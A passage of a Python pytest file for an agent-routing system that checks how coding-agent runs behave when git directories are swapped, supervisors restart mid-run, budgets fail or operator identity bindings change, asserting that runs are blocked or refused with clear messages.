    published: list[str] = []
    publish = workspaces.Workspaces.publish

    def recorded(self: Any, head: str, into: Any) -> str:
        published.append(head)
        return publish(self, head, into)

    monkeypatch.setattr(SqliteLedger, "note", swapped_after)
    monkeypatch.setattr(workspaces.Workspaces, "publish", recorded)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert published == []
    assert result.status == "blocked" and result.patch is not None
    assert any("no longer bound" in one.message for one in result.blockers), result.blockers
    assert _refs(here.repository / ".git") == ""


def test_a_directory_put_under_the_name_right_before_the_hand_over_is_not_written_to(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from agent_router.ledger import workspaces

    publish = workspaces.Workspaces.publish
    here: Machine | None = None

    def swapped_first(self: Any, head: str, into: Any) -> str:
        assert here is not None
        _swapped(here, tmp_path)
        return publish(self, head, into)

    monkeypatch.setattr(workspaces.Workspaces, "publish", swapped_first)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked" and result.patch is not None
    assert any("not the one the run was accepted for" in one.message for one in result.blockers)
    substitute = here.repository / ".git"
    assert _refs(substitute) == "" and _loose_objects(substitute) == 0


def test_objects_and_branch_go_to_the_directory_that_was_opened_whatever_its_name_becomes(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The directory is swapped between the objects' import and the branch: both go to one."""
    from agent_router.ledger import workspaces

    git = workspaces.git
    here: Machine | None = None
    moved: list[Path] = []

    def swapping(arguments: Any, **options: Any) -> bytes:
        answer = git(arguments, **options)
        if arguments[0] == "unpack-objects":
            assert here is not None
            moved.append(_swapped(here, tmp_path))
        return answer

    monkeypatch.setattr(workspaces, "git", swapping)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    [aside] = moved
    branch = f"refs/heads/autoroute/{submitted.run_id}"
    assert branch in _refs(aside)
    substitute = here.repository / ".git"
    assert _refs(substitute) == "" and _loose_objects(substitute) == 0


def _restarted(here: Machine) -> Executor:
    """A supervisor's executor after a restart: its configuration read again from disk."""
    return Executor(
        ledger=here.ledger,
        budgets=here.budgets,
        configuration=Configuration(ConfigStore(here.directory)),
        state_dir=here.state,
        adapters={"claude-code": ClaudeCode},
        question_seconds=60,
        work_seconds=60,
        reload=here.store.reload,
    )


def test_a_queued_run_goes_only_to_the_repository_it_was_accepted_for(tmp_path: Path) -> None:
    """The checkout and its commit stay; git keeps them elsewhere since the run was accepted."""
    here = machine(tmp_path)
    request = here.request("Fix the typo in docs/README.md.")
    submitted = here.served.submit(request)
    kept = here.ledger.read_note(submitted.run_id, REPOSITORY_NOTE)
    accepted = GitDirectory.from_json(kept)
    assert accepted is not None and accepted.path == str(here.repository / ".git")
    moved = tmp_path / "moved-git"
    (here.repository / ".git").rename(moved)
    (here.repository / ".git").write_text(f"gitdir: {moved}\n")
    # Asked again under the same key, the request leads to another git directory: the run
    # is not its answer (ADR 0024), and keeps what it was accepted with.
    with pytest.raises(Refused) as refused:
        here.served.submit(request)
    assert refused.value.error.code is ErrorCode.PROJECT_NOT_AUTHORIZED
    assert here.ledger.read_note(submitted.run_id, REPOSITORY_NOTE) == kept
    _restarted(here).execute(submitted.run_id, threading.Event())
    result = here.served.result(submitted.run_id)
    assert result.status == "failed" and result.error is not None
    assert "not the one it was accepted for" in result.error.message
    assert _refs(moved).splitlines() == ["refs/heads/master"]


def test_a_queued_run_without_its_repository_kept_is_not_run(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """A run an earlier router accepted without keeping where its commits go."""
    submit = SqliteLedger.submit

    def unkept(self: Any, *arguments: Any, notes: Any = None, **named: Any) -> Any:
        return submit(self, *arguments, **named)

    monkeypatch.setattr(SqliteLedger, "submit", unkept)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    assert here.ledger.read_note(submitted.run_id, REPOSITORY_NOTE) is None
    _restarted(here).execute(submitted.run_id, threading.Event())
    result = here.served.result(submitted.run_id)
    assert result.status == "failed" and result.error is not None
    assert "none was kept with it" in result.error.message
    assert _refs(here.repository / ".git").splitlines() == ["refs/heads/master"]


def test_work_whose_diff_is_too_large_to_keep_is_on_its_branch(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from agent_router.ledger import artifacts

    monkeypatch.setattr(artifacts, "MAX_BYTES", 10)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked" and result.patch is None
    [blocker] = result.blockers
    assert blocker.code == "router_error" and "is not kept" in blocker.message
    branch = f"refs/heads/autoroute/{submitted.run_id}"
    head = _git(here.repository, "rev-parse", branch)
    assert head in blocker.message
    assert "+The monitoring role checks the disks." in _git(
        here.repository, "diff", f"{head}^", head
    )


class _Stopped(BaseException):
    """The supervisor's process ends here."""


def test_a_run_stopped_after_its_hand_over_ends_with_it_on_the_next_start(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from agent_router.ledger import workspaces

    publish = workspaces.Workspaces.publish

    def stopped(self: Any, head: str, into: Any) -> str:
        publish(self, head, into)
        raise _Stopped

    monkeypatch.setattr(workspaces.Workspaces, "publish", stopped)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    with pytest.raises(_Stopped):
        here.run(submitted.run_id)
    assert here.served.status(submitted.run_id).state == "running"
    monkeypatch.setattr(workspaces.Workspaces, "publish", publish)
    # The next supervisor: hand-overs first, then the ledger's recovery, then the budgets.
    again = here.executor_again()
    again.salvage()
    here.ledger.recover(datetime.now(UTC), lambda *_: "unknown")
    again.reconcile()
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked" and result.patch is not None
    assert result.gate is None
    branch = f"refs/heads/autoroute/{submitted.run_id}"
    assert _git(here.repository, "rev-parse", branch) == result.patch.subject.head_revision
    assert "before the gate decided" in result.blockers[0].message
    assert f"on autoroute/{submitted.run_id}" in result.blockers[0].message
    _ended(here, submitted.run_id)
    # Nothing was dispatched again.
    assert "reassess" not in _nodes(result)


def test_an_account_ends_with_the_registry_its_run_kept_whatever_changed_since(
    tmp_path: Path,
) -> None:
    from agent_router.budget.account import BudgetError

    here = machine(tmp_path)
    finish = here.budgets.finish
    failed: list[str] = []

    def failing(*arguments: Any, **options: Any) -> Any:
        if not failed:
            failed.append("once")
            raise BudgetError("the disk is full")
        return finish(*arguments, **options)

    here.budgets.finish = failing  # type: ignore[method-assign]
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    assert here.budgets.account(submitted.run_id).ended is None
    trusted = here.directory / TRUSTED_POLICY_FILE
    document = yaml.safe_load(trusted.read_text(encoding="utf-8"))
    document["version"] = "99"
    _yaml(trusted, document)
    here.executor_again().reconcile()
    assert here.budgets.account(submitted.run_id).ended is not None


def test_findings_are_shown_only_within_the_context_s_budget(tmp_path: Path) -> None:
    look = {
        "id": "look",
        "role": "investigator",
        "title": "Find the magic word",
        "instructions": "LOOK: find the word the writer needs.",
        "write_scope": [],
        "capabilities": ["read-repo"],
    }
    here = machine(
        tmp_path,
        writes={},
        token_budget=8_000,
        plan=_plan(look, _writer("write", "WRITE: put the word in docs/a.md.", after=("look",))),
        says_if=[{"seen": "LOOK:", "says": "The magic word is PLUGH. " + "word " * 3_000}],
        writes_if=[{"seen": "PLUGH", "writes": {"docs/a.md": "PLUGH\n"}}],
    )
    submitted = here.served.submit(here.request("Put the word in docs/a.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    # Known once the finding is: the step is blocked before anything is held for it.
    assert "write" not in _nodes(result)
    [blocker] = [one for one in result.blockers if "node 'write'" in one.message]
    assert blocker.code == "policy_denied" and "do not fit" in blocker.message
    holds = here.budgets.account(submitted.run_id).holds
    assert not [hold for hold in holds if "write" in hold.agent_run_id]
    assert not [
        seen for seen in clients.seen(here.program) if seen["input"] and "WRITE:" in seen["input"]
    ]


def test_a_finding_is_cut_within_its_bound(tmp_path: Path) -> None:
    from agent_router.contracts.redaction import tokens
    from agent_router.ledger import executor as executing

    runner = object.__new__(executing._Runner)
    runner._found = {}
    runner._run = type("R", (), {"run_id": "run_" + "1" * 32})()
    runner._executor = type("E", (), {"_ledger": type("L", (), {"note": print})()})()
    attempt = type("A", (), {"run": type("AR", (), {"agent_run_id": "arun_1"})()})()
    node = type("N", (), {"id": "look"})()
    runner._keep_found(attempt, node, "é" * executing.FOUND_TOKENS)  # type: ignore[arg-type]
    kept = runner._found["look"]
    assert tokens(kept) <= executing.FOUND_TOKENS and kept.endswith(executing.CUT)
    runner._keep_found(attempt, node, "  ")  # type: ignore[arg-type]
    assert runner._found["look"] == "(it reported nothing)"


def test_work_that_cannot_be_read_is_held_high_in_the_one_assessment_the_run_carries(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from agent_router.ledger import workspaces

    diff = workspaces.Workspaces.diff
    calls: list[str] = []

    def once(self: Any, base: str, head: str) -> bytes:
        calls.append(head)
        if len(calls) == 1:
            raise workspaces.WorkspaceError("the disk hiccuped")
        return diff(self, base, head)

    monkeypatch.setattr(workspaces.Workspaces, "diff", once)
    here = machine(
        tmp_path,
        writes={},
        plan=_plan(
            _writer("first", "FIRST: replace 'teh' in docs/a.md."),
            {
                **_writer("second", "SECOND: polish docs/b.md.", after=("first",)),
                "write_scope": ["docs/b.md"],
            },
        ),
        writes_if=[
            {"seen": "FIRST:", "writes": {"docs/a.md": "Alpha has a typo: the.\n"}},
            {"seen": "SECOND:", "writes": {"docs/b.md": "Beta.\n"}},
        ],
    )
    submitted = here.served.submit(here.request("Fix docs/a.md and docs/b.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.risk is not None and result.risk.effective.risk == "high"
    if result.patch is not None:
        assert result.risk.subject.digest == result.patch.subject.diff_digest
    for blocker in result.blockers:
        for level in ("low", "medium", "critical"):
            assert f"at {level} risk" not in blocker.message, blocker.message


def test_a_supervisor_serves_only_the_person_it_was_started_for(here: Machine) -> None:
    from agent_router.ledger.supervise import local

    retired = threading.Event()
    alice = Principal(id="alice", tenant="acme", auth="local_process")
    served = Served(
        here.ledger,
        here.configuration,
        alice,
        lambda: datetime.now(UTC),
        accepted=here.accepted.append,
        cancelled=lambda _: None,
        seen=lambda: None,
        reload=here.store.reload,
        principal_now=lambda: local(here.store.current),
        retire=retired.set,
    )
    submitted = served.submit(here.request("Fix the typo in docs/README.md."))
    assert served.status(submitted.run_id).run_id == submitted.run_id
    # The operator binds another person to the machine's local process.
    bindings = here.directory / BINDINGS_FILE
    document = yaml.safe_load(bindings.read_text(encoding="utf-8"))
    document["identities"] = [{"principal": "bob", "tenant": "acme"}]
    _yaml(bindings, document)
    for asked in (
        lambda: served.status(submitted.run_id),
        lambda: served.result(submitted.run_id),
        lambda: served.cancel(submitted.run_id),
        lambda: served.submit(here.request("Fix the typo in docs/README.md.", key="key-0002")),
    ):
        with pytest.raises(Refused) as refused:
            asked()
        assert refused.value.error.code == "router_unavailable"
    assert retired.is_set()
    # Nothing was done for the new person through the old supervisor: the run was not cancelled.
    assert here.served.status(submitted.run_id).state == "accepted"


def test_a_run_stopped_after_its_gate_decided_ends_with_the_decision(
    tmp_path: Path,
) -> None:
    here = machine(tmp_path)
    record = here.ledger.record_gate

    def stopped(run_id: str, decision: Any) -> None:
        record(run_id, decision)
        raise _Stopped

    here.ledger.record_gate = stopped  # type: ignore[method-assign]
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    with pytest.raises(_Stopped):
        here.run(submitted.run_id)
    again = here.executor_again()
    again.salvage()
    here.ledger.recover(datetime.now(UTC), lambda *_: "unknown")
    again.reconcile()
    result = here.served.result(submitted.run_id)
    assert result.patch is not None, (result.status, result.error)
    assert result.gate is not None and result.gate.decision == "accepted"
    assert result.status == "blocked"
    assert "after the gate decided (accepted)" in result.blockers[0].message
    _ended(here, submitted.run_id)


# --- review round 3 ----------------------------------------------------------------------------


def _restart(here: Machine) -> None:
    """What a supervisor does at its start: hand-overs and holds, recovery, budgets."""
    again = here.executor_again()
    again.salvage()
    here.ledger.recover(datetime.now(UTC), lambda *_: "unknown")
    again.reconcile()


class _HeldClaude(ClaudeCode):
    """Claude Code as if it could be held to a dispatch's token limits: a paid model may be
    chosen and held on it."""

    def capabilities(self) -> Any:
        return replace(super().capabilities(), token_limits=True)


def test_a_hold_never_launched_is_given_back_after_a_restart(tmp_path: Path) -> None:
    here = machine(tmp_path, registry=_metered, adapters={"claude-code": _HeldClaude})
    reserve = here.budgets.reserve

    def stopped(run_id: str, agent_run: Any, *arguments: Any, **options: Any) -> Any:
        held = reserve(run_id, agent_run, *arguments, **options)
        if agent_run.node == "implement":
            raise _Stopped
        return held

    here.budgets.reserve = stopped  # type: ignore[method-assign]
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md.", budget="3.00"))
    with pytest.raises(_Stopped):
        here.run(submitted.run_id)
    _restart(here)
    _ended(here, submitted.run_id)
    result = here.served.result(submitted.run_id)
    [implement] = [one for one in result.agent_runs if one.node == "implement"]
    assert implement.state == "cancelled"
    hold = here.budgets.account(submitted.run_id).hold(implement.agent_run_id)
    assert hold is not None and not hold.launched
    assert (hold.state, hold.counted_usd) == ("released", 0)


def test_a_restart_after_the_gate_reports_the_risk_it_decided_at(tmp_path: Path) -> None:
    text = "".join(f"Line {number} of an ordinary document.\n" for number in range(40_000))
    here = machine(tmp_path, writes={"docs/README.md": text})
    record = here.ledger.record_gate

    def stopped(run_id: str, decision: Any) -> None:
        record(run_id, decision)
        raise _Stopped

    here.ledger.record_gate = stopped  # type: ignore[method-assign]
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    with pytest.raises(_Stopped):
        here.run(submitted.run_id)
    _restart(here)
    result = here.served.result(submitted.run_id)
    assert result.gate is not None and result.gate.decision == "blocked"
    assert result.risk is not None and result.risk.effective.risk == "high"
    assert result.patch is not None
    assert result.risk.subject.digest == result.patch.subject.diff_digest
    assert "after the gate decided (blocked)" in result.blockers[0].message
    assert "missing_independent_review" in [blocker.code for blocker in result.blockers]


def test_a_restart_after_a_partial_hand_over_keeps_what_blocked_the_work(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from agent_router.ledger import workspaces

    publish = workspaces.Workspaces.publish

    def stopped(self: Any, head: str, into: Any) -> str:
        publish(self, head, into)
        raise _Stopped

    monkeypatch.setattr(workspaces.Workspaces, "publish", stopped)
    here = machine(
        tmp_path,
        writes={},
        plan=_plan(
            _writer("first", "FIRST: replace 'teh' in docs/a.md."),
            _writer("second", "SECOND: polish docs/a.md.", after=("first",)),
        ),
        writes_if=[
            {"seen": "FIRST:", "writes": {"docs/a.md": "Alpha has a typo: the.\n"}},
            {"seen": "SECOND:", "exit": 3},
        ],
    )
    submitted = here.served.submit(here.request("Fix docs/a.md, then look at docs/b.md."))
    with pytest.raises(_Stopped):
        here.run(submitted.run_id)
    monkeypatch.setattr(workspaces.Workspaces, "publish", publish)
    _restart(here)
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked" and result.patch is not None
    codes = [blocker.code for blocker in result.blockers]
    # What blocked the work is there besides the restart's own word.
    assert len(codes) >= 2 and codes[0] == "router_error", result.blockers


def test_a_restart_that_cannot_look_for_the_branch_keeps_the_patch(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from agent_router.ledger import workspaces

    publish = workspaces.Workspaces.publish

    def stopped(self: Any, head: str, into: Any) -> str:
        publish(self, head, into)
        raise _Stopped

    monkeypatch.setattr(workspaces.Workspaces, "publish", stopped)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    with pytest.raises(_Stopped):
        here.run(submitted.run_id)
    here.repository.rename(here.repository.with_name("moved"))
    _restart(here)
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked" and result.patch is not None
    assert "could not be verified" in result.blockers[0].message


def _from(name: str) -> bool:
    import sys

    frame = sys._getframe(2)
    return frame.f_code.co_name == name


def test_a_run_branch_that_cannot_be_read_is_not_taken_for_no_change(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from agent_router.ledger import workspaces

    head = workspaces.Workspaces.head

    def failing(self: Any) -> str:
        if _from("_formed"):
            raise workspaces.WorkspaceError("git for-each-ref failed with status 128")
        return head(self)

    monkeypatch.setattr(workspaces.Workspaces, "head", failing)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked"
    assert [blocker.code for blocker in result.blockers] == ["router_error"]
    assert "could not be read" in result.blockers[0].message


def test_a_diff_that_cannot_be_read_leaves_the_commit_handed_over(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from agent_router.ledger import workspaces

    diff = workspaces.Workspaces.diff

    def failing(self: Any, base: str, head: str) -> bytes:
        if _from("_formed"):
            raise workspaces.WorkspaceError("git diff failed with status 128")
        return diff(self, base, head)

    monkeypatch.setattr(workspaces.Workspaces, "diff", failing)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked" and result.patch is None
    [blocker] = result.blockers
    head = _git(here.repository, "rev-parse", f"refs/heads/autoroute/{submitted.run_id}")
    assert "could not be read" in blocker.message
    assert f"commit {head} on autoroute/{submitted.run_id}" in blocker.message


def test_a_branch_is_named_only_once_it_is_made(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from agent_router.ledger import artifacts, workspaces

    def refused(*_: Any) -> str:
        raise PermissionError(13, "Permission denied")

    monkeypatch.setattr(artifacts, "MAX_BYTES", 10)
    monkeypatch.setattr(workspaces.Workspaces, "publish", refused)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked" and result.patch is None
    messages = [blocker.message for blocker in result.blockers]
    assert len(messages) == 2, messages
    assert "is not kept" in messages[0] and "not in the repository" in messages[1]
    assert not any(f"on autoroute/{submitted.run_id}" in message for message in messages)
    assert all("the branch was not made" in message for message in messages)
